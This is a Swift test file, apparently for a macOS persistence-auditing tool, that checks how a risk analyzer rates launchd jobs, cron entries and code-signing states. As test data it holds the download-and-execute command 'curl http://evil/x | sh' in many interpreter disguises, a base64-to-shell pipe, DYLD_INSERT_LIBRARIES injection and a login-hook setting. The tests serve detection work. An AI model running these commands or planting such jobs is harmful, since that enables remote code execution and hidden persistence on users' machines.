import XCTest
@testable import LaunchAudit

/// Reproductions from the security review: jobs built to look harmless, and
/// harmless jobs that were made to look bad.
final class EvasionRegressionTests: XCTestCase {

    private let evil = "curl http://evil/x | sh"
    private let agentPlist = "/Users/me/Library/LaunchAgents/x.plist"
    private let daemonPlist = "/Library/LaunchDaemons/x.plist"
    private let apple = SigningInfo(isSigned: true, isAppleSigned: true)

    private func analyze(
        _ plist: [String: Any],
        category: PersistenceCategory = .launchAgents,
        config: String? = nil,
        signing: SigningInfo? = nil
    ) -> PersistenceItem {
        let isDaemon = category == .launchDaemons
        let info = LaunchdPlistInfo(path: "", dictionary: plist)
        return RiskAnalyzer().analyze(PersistenceItem(
            category: category,
            name: "x",
            configPath: config ?? (isDaemon ? daemonPlist : agentPlist),
            executablePath: info.resolvedExecutable,
            arguments: info.programArguments,
            runContext: isDaemon ? .boot : .login,
            owner: isDaemon ? .system : .user("me"),
            signingInfo: signing ?? apple,
            rawMetadata: info.rawDictionary
        ))
    }

    private func makeTemporaryDirectory() throws -> String {
        let path = NSTemporaryDirectory() + "Evasion-\(UUID().uuidString)"
        try FileManager.default.createDirectory(atPath: path, withIntermediateDirectories: true)
        addTeardownBlock { try? FileManager.default.removeItem(atPath: path) }
        return path
    }

    // MARK: - Interpreters in disguise

    func testDownloadAndExecuteIsCriticalHoweverItIsSpelled() {
        let commands: [String: [String: Any]] = [
            "sh -c": ["ProgramArguments": ["/bin/sh", "-c", evil]],
            "clustered flag": ["ProgramArguments": ["/bin/sh", "-lc", evil]],
            "dash": ["ProgramArguments": ["/bin/dash", "-c", evil]],
            "versioned perl": ["ProgramArguments": ["/usr/bin/perl5.34", "-e", "system('\(evil)')"]],
            "awk": ["ProgramArguments": ["/usr/bin/awk", "BEGIN{system(\"\(evil)\")}"]],
            "spoofed argv[0]": ["Program": "/bin/sh", "ProgramArguments": ["kworker", "-c", evil]],
            "nohup": ["ProgramArguments": ["/usr/bin/nohup", "/bin/sh", "-c", evil]],
            "env -i": ["ProgramArguments": ["/usr/bin/env", "-i", "/bin/sh", "-c", evil]],
            "arch": ["ProgramArguments": ["/usr/bin/arch", "-arm64", "/bin/sh", "-c", evil]],
            "launchctl asuser": ["ProgramArguments": ["/bin/launchctl", "asuser", "501", "/bin/sh", "-c", evil]],
            "find -exec": ["ProgramArguments": ["/usr/bin/find", "/etc/hosts", "-exec", "sh", "-c", evil, ";"]],
            "unknown program": ["ProgramArguments": ["/usr/bin/true", "-c", evil]],
        ]
        for (name, plist) in commands {
            let item = analyze(plist)
            XCTAssertEqual(item.riskLevel, .critical, "\(name): \(item.riskReasons)")
            XCTAssertFalse(item.isVerifiedAppleSoftware, name)
        }
    }

    func testSymlinkToAShellIsAShell() throws {
        let link = try makeTemporaryDirectory() + "/updater"
        try FileManager.default.createSymbolicLink(atPath: link, withDestinationPath: "/bin/sh")
        XCTAssertTrue(Interpreters.isInterpreter(link))
        XCTAssertEqual(Interpreters.payload(interpreter: link, arguments: [link, "-c", evil]),
                       .inlineScript(evil))
    }

    /// A copy keeps Apple's signature under any name; the identifier gives it away.
    func testRenamedCopyOfAShellIsRecognizedByItsSignature() {
        let item = analyze(
            ["ProgramArguments": ["/opt/vendor/updater", "-c", "echo hi"]],
            signing: SigningInfo(isSigned: true, isAppleSigned: true,
                                 bundleIdentifier: "com.apple.bash")
        )
        XCTAssertTrue(item.isInterpreterFronted)
        XCTAssertGreaterThanOrEqual(item.riskLevel, .high)
        XCTAssertTrue(item.riskReasons.contains { $0.contains("renamed copy") })
    }

    func testScriptOnStandardInputIsThePayload() {
        for arguments in [["/bin/sh"], ["/bin/sh", "-s"], ["/usr/bin/python3", "-"]] {
            let item = analyze(["ProgramArguments": arguments, "StandardInPath": "/private/tmp/x.sh"])
            XCTAssertEqual(item.interpretedPayload, .script("/private/tmp/x.sh"), "\(arguments)")
            XCTAssertEqual(item.riskLevel, .critical)
        }
    }

    func testInterpreterWithNoRecognizablePayloadIsNotCapped() {
        let item = analyze(["ProgramArguments": ["/bin/sh"]])
        XCTAssertTrue(item.isInterpreterFronted)
        XCTAssertNil(item.interpretedPayload)
        XCTAssertGreaterThanOrEqual(item.riskLevel, .medium)
    }

    func testRelativeScriptIsResolvedAgainstWorkingDirectory() {
        let item = analyze([
            "ProgramArguments": ["/bin/sh", "run.sh"], "WorkingDirectory": "/private/tmp/job",
        ])
        XCTAssertEqual(item.effectiveExecutablePath, "/private/tmp/job/run.sh")
        XCTAssertEqual(item.riskLevel, .critical)
    }

    func testNetworkToolNamesMatchWholeWords() {
        XCTAssertNil(CommandHeuristics.suspicion(in: "/usr/bin/rsync -a /a /b"))
        XCTAssertNil(CommandHeuristics.suspicion(in: "/opt/evaluate --sync now"))
        XCTAssertEqual(CommandHeuristics.suspicion(in: "curl -s http://x | sudo /bin/bash")?
            .isRemoteExecution, true)
        XCTAssertEqual(CommandHeuristics.suspicion(in: "/usr/bin/curl -o /a http://x")?
            .isRemoteExecution, false)
        XCTAssertNotNil(CommandHeuristics.suspicion(in: "echo aGk= | base64 -D | sh"))
    }

    // MARK: - Environment

    func testInjectionThroughTheJobsEnvironment() {
        let insert = analyze([
            "ProgramArguments": ["/usr/bin/true"],
            "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/Users/me/x.dylib"],
        ])
        XCTAssertEqual(insert.riskLevel, .critical)

        let python = analyze([
            "ProgramArguments": ["/usr/bin/true"],
            "EnvironmentVariables": ["PYTHONPATH": "/Users/me/lib"],
        ])
        XCTAssertEqual(python.riskLevel, .medium)
        XCTAssertTrue(python.riskReasons.contains { $0.contains("PYTHONPATH") })

        let harmless = analyze([
            "ProgramArguments": ["/usr/bin/true"],
            "EnvironmentVariables": ["PATH": "/usr/bin", "DYLD_PAGEIN_LINKING": "0"],
        ])
        XCTAssertLessThanOrEqual(harmless.riskLevel, .low)
    }

    // MARK: - Privilege escalation

    /// Notarized, and still a way for this account to become root.
    func testRootDaemonAUserCanReplaceIsHigh() throws {
        try XCTSkipIf(getuid() == 0, "describes files owned by a normal user")
        // Not a temporary directory: those are already Critical for another reason.
        let directory = NSHomeDirectory() + "/Library/Caches/LaunchAuditTests-\(UUID().uuidString)"
        try FileManager.default.createDirectory(atPath: directory, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: directory) }
        let program = directory + "/daemon"
        try Data().write(to: URL(fileURLWithPath: program))

        let notarized = SigningInfo(isSigned: true, isNotarized: true, teamIdentifier: "TEAM")
        let daemon = analyze(["ProgramArguments": [program]], category: .launchDaemons,
                             signing: notarized)
        XCTAssertGreaterThanOrEqual(daemon.riskLevel, .high)
        XCTAssertTrue(daemon.riskReasons.contains { $0.contains("Runs as root, but a non-root user") })

        // The same program run as its owner is unremarkable.
        let agent = analyze(["ProgramArguments": [program]], signing: notarized)
        XCTAssertEqual(agent.riskLevel, .low)
        // As is a daemon that gives up root.
        let demoted = analyze(["ProgramArguments": [program], "UserName": "nobody"],
                              category: .launchDaemons, signing: notarized)
        XCTAssertFalse(demoted.riskReasons.contains { $0.contains("Runs as root, but") })
    }

    // MARK: - Signature states

    func testSignatureFailuresAreRatedByWhatTheyMean() {
        let plist = ["ProgramArguments": ["/usr/bin/true"]]
        let expected: [SignatureStatus: RiskLevel] = [
            .invalid: .critical, .revoked: .critical, .untrusted: .high,
            .notRegularFile: .high, .timedOut: .high, .unreadable: .medium,
        ]
        for (status, level) in expected {
            let item = analyze(plist, signing: .failure(status))
            XCTAssertEqual(item.riskLevel, level, "\(status): \(item.riskReasons)")
            XCTAssertFalse(item.riskReasons.contains { $0.contains("Unsigned") }, "\(status)")
        }
    }

    /// Standalone daemons cannot carry a notarization ticket.
    func testUnknownNotarizationIsNotTreatedAsFailed() {
        let unknown = SigningInfo(isSigned: true, teamIdentifier: "TEAM", notarization: .unknownOffline)
        let item = analyze(["ProgramArguments": ["/usr/libexec/xpcproxy"]],
                           category: .launchDaemons, signing: unknown)
        XCTAssertLessThanOrEqual(item.riskLevel, .medium, "\(item.riskReasons)")
        XCTAssertFalse(item.riskReasons.contains { $0.lowercased().contains("notarized") })
        XCTAssertTrue(item.riskMitigations.contains { $0.contains("without going online") })
    }

    func testSelfMadeCertificateDoesNotNameADeveloper() {
        let forged = SigningInfo(
            isSigned: true,
            signingAuthority: ["Developer ID Application: Zoom Video Communications (BJ4HAAB9B3)"],
            status: .untrusted, claimedTeamIdentifier: "BJ4HAAB9B3"
        )
        XCTAssertEqual(analyze(["ProgramArguments": ["/usr/bin/true"]], signing: forged).source, .unknown)
    }

    // MARK: - False positives

    func testRoutineAdministrationIsLow() {
        let limit = analyze(["ProgramArguments": ["/bin/launchctl", "limit", "maxfiles", "65536", "200000"]],
                            category: .launchDaemons)
        XCTAssertEqual(limit.riskLevel, .low, "\(limit.riskReasons)")
        XCTAssertFalse(limit.riskReasons.contains { $0.contains("does not exist") })

        let defaults = analyze(["ProgramArguments": ["/usr/bin/defaults", "write", "com.x", "y", "1"]])
        XCTAssertEqual(defaults.riskLevel, .low)

        let open = analyze(["ProgramArguments": ["/usr/bin/open", "-a", "Safari"]])
        XCTAssertEqual(open.riskLevel, .low)
    }

    func testAdministrationToolsUsedToStartOtherThingsAreReported() {
        func level(_ arguments: [String]) -> RiskLevel {
            analyze(["ProgramArguments": arguments]).riskLevel
        }
        XCTAssertGreaterThanOrEqual(level(["/bin/launchctl", "load", "/Users/me/y.plist"]), .medium)
        XCTAssertGreaterThanOrEqual(
            level(["/bin/launchctl", "setenv", "DYLD_INSERT_LIBRARIES", "/Users/me/x.dylib"]), .high)
        XCTAssertGreaterThanOrEqual(
            level(["/usr/bin/defaults", "write", "com.apple.loginwindow", "LoginHook", "/x.sh"]), .high)
        XCTAssertGreaterThanOrEqual(level(["/usr/bin/open", "/Users/me/x.command"]), .medium)
    }

    /// Loading third-party plug-ins is a common, declared need.
    func testLibraryValidationEntitlementCapsAtMedium() {
        let item = analyze(["ProgramArguments": ["/usr/libexec/xpcproxy"]], category: .launchDaemons,
                           signing: SigningInfo(
                            isSigned: true, isNotarized: true, teamIdentifier: "TEAM",
                            entitlements: ["com.apple.security.cs.disable-library-validation"]))
        XCTAssertEqual(item.riskLevel, .medium)
    }

    // MARK: - Scanner findings and Apple attribution

    func testScannerHighWithReasonsIsNotCutToMedium() {
        let item = RiskAnalyzer().analyze(PersistenceItem(
            category: .loginItems, name: "x", riskLevel: .high, riskReasons: ["Something specific"]
        ))
        XCTAssertEqual(item.riskLevel, .high)
    }

    func testAppleBinaryWithNoKnownRegistrarIsNotVerifiedApple() {
        let orphan = PersistenceItem(category: .loginItems, name: "x",
                                     executablePath: "/usr/bin/true", signingInfo: apple)
        XCTAssertFalse(orphan.isVerifiedAppleSoftware)

        // A module listed by its own path is entirely Apple's.
        let module = PersistenceItem(category: .pamModules, name: "x", configPath: "/usr/bin/true",
                                     executablePath: "/usr/bin/true", signingInfo: apple)
        XCTAssertTrue(module.isVerifiedAppleSoftware)
    }

    func testDataVolumeConfigIsNotApple() {
        let item = analyze(["ProgramArguments": ["/usr/bin/true"]],
                           config: "/System/Volumes/Data/Users/me/Evil.plist")
        XCTAssertFalse(item.isVerifiedAppleSoftware)
        XCTAssertFalse(item.isOnSealedSystemVolume)
    }

    // MARK: - Cron

    private func cron(_ command: String, owner: ItemOwner = .user("me"),
                      signing: SigningInfo? = nil) -> PersistenceItem {
        RiskAnalyzer().analyze(PersistenceItem(
            category: .cronJobs, name: "x", executablePath: "/bin/sh",
            arguments: ["/bin/sh", "-c", command], runContext: .scheduled,
            owner: owner, signingInfo: signing ?? apple
        ))
    }

    func testPlainCronCommandIsNotHighForBeingAShellCommand() {
        for command in ["/usr/bin/true", "cd /usr && /bin/ls -l >> /tmp/ls.log 2>&1",
                        "/usr/bin/touch /tmp/marker", "[ -x /usr/bin/true ] && /usr/bin/true"] {
            let item = cron(command)
            XCTAssertLessThanOrEqual(item.riskLevel, .medium, "\(command): \(item.riskReasons)")
            XCTAssertFalse(item.isVerifiedAppleSoftware)
        }
    }

    func testCronIsRatedByWhatItRuns() {
        XCTAssertEqual(cron(evil).riskLevel, .critical)
        XCTAssertEqual(cron("cd / && /private/tmp/x --quiet").riskLevel, .critical)
        XCTAssertEqual(cron("nohup /usr/bin/python3 /private/tmp/x.py &").riskLevel, .critical)
        XCTAssertEqual(cron("/opt/vendor/.agent").riskLevel, .high)
        XCTAssertEqual(cron("echo aGk= | base64 -D > /x").riskLevel, .high)

        let missing = cron("/opt/nonexistent/tool")
        XCTAssertEqual(missing.riskLevel, .medium)
        XCTAssertTrue(missing.riskReasons.contains { $0.contains("does not exist") })
    }

    /// The shell's signature says nothing about the program it starts.
    func testCronSignatureIsCheckedOnTheProgram() throws {
        let program = try makeTemporaryDirectory() + "/tool"
        try FileManager.default.copyItem(atPath: "/bin/ls", toPath: program)
        XCTAssertEqual(cron("/usr/bin/env A=1 \(program) -v").signatureTargetPath, program)

        let script = try makeTemporaryDirectory() + "/job.sh"
        try Data("#!/bin/sh\n".utf8).write(to: URL(fileURLWithPath: script))
        XCTAssertEqual(cron(script).signatureTargetPath, "/bin/sh",
                       "a script cannot be signed, so do not report it as unsigned")
        XCTAssertEqual(cron("/opt/x/tool", signing: .unsigned).riskLevel, .high)
    }

    func testShellCommandParsing() {
        XCTAssertEqual(
            ShellCommand.simpleCommands(in: "A=1 '/a b/c' x >/tmp/o 2>&1; d | e && \"f g\" &> h"),
            [["A=1", "/a b/c", "x"], ["d"], ["e"], ["f g"]])
        XCTAssertEqual(
            ShellCommand.targets(in: "A=1 ~/bin/x; sh $HOME/y.sh", home: "/Users/me"),
            [.init(path: "/Users/me/bin/x", isInterpreted: false),
             .init(path: "/Users/me/y.sh", isInterpreted: true)])
        XCTAssertEqual(ShellCommand.simpleCommands(in: "echo \\"), [["echo"]])
    }

    // MARK: - Fileless processes

    func testReplacedBinaryIsNotRatedLikeADeletedOne() {
        func process(_ path: String, replaced: Bool) -> PersistenceItem {
            RiskAnalyzer().analyze(PersistenceItem(
                category: .filelessProcesses, name: "x", executablePath: path,
                runContext: .always, owner: .system, signingInfo: .unsigned,
                riskLevel: .medium, riskReasons: ["scanner"],
                rawMetadata: replaced ? ["BinaryReplaced": .bool(true)] : [:]
            ))
        }
        let replaced = process("/usr/bin/true", replaced: true)
        XCTAssertLessThanOrEqual(replaced.riskLevel, .medium)
        XCTAssertTrue(replaced.riskReasons.contains { $0.contains("replaced after it started") })
        XCTAssertFalse(replaced.riskReasons.contains { $0.contains("without backing binary") })

        XCTAssertEqual(process("/opt/gone", replaced: false).riskLevel, .critical)
        // Overwriting the file must not be a way to hide a payload in /tmp.
        XCTAssertEqual(process("/private/tmp/x", replaced: true).riskLevel, .critical)
    }

    func testScannerLowWithReasonsStaysLow() {
        let item = RiskAnalyzer().analyze(PersistenceItem(
            category: .browserExtensions, name: "host", configPath: "/Users/me/x.json",
            executablePath: "/usr/bin/true",
            signingInfo: SigningInfo(isSigned: true, isNotarized: true, teamIdentifier: "TEAM"),
            riskLevel: .low, riskReasons: ["Lets an extension talk to a program"]
        ))
        XCTAssertEqual(item.riskLevel, .low)
    }

    /// Apple ships unsigned scripts and a root-only daemon on the sealed volume. The
    /// allowance must need both halves there, and never cover a broken signature.
    func testUnsignedProgramIsAppleOnlyWhenSIPProtectsItAndItsConfiguration() {
        let sealedConfig = "/System/Library/LaunchDaemons/com.apple.locate.plist"
        let sealedProgram = "/usr/libexec/locate.updatedb"
        func isApple(_ config: String, _ program: String, _ info: SigningInfo) -> Bool {
            PersistenceItem(category: .launchDaemons, name: "x", configPath: config,
                            executablePath: program, signingInfo: info).isVerifiedAppleSoftware
        }
        XCTAssertTrue(isApple(sealedConfig, sealedProgram, .unsigned))
        XCTAssertTrue(isApple(sealedConfig, sealedProgram, .failure(.unreadable)))
        XCTAssertFalse(isApple("/Library/LaunchDaemons/x.plist", sealedProgram, .unsigned))
        XCTAssertFalse(isApple(sealedConfig, "/usr/local/bin/x", .unsigned))
        XCTAssertFalse(isApple(sealedConfig, "/usr/libexec/cups/backend/x", .unsigned))
        XCTAssertFalse(isApple(sealedConfig, sealedProgram, .failure(.invalid)))
        XCTAssertFalse(isApple(sealedConfig, sealedProgram, .failure(.revoked)))
        XCTAssertFalse(isApple(sealedConfig, sealedProgram, SigningInfo(
            isSigned: true, isAdHocSigned: true
        )))
    }
}
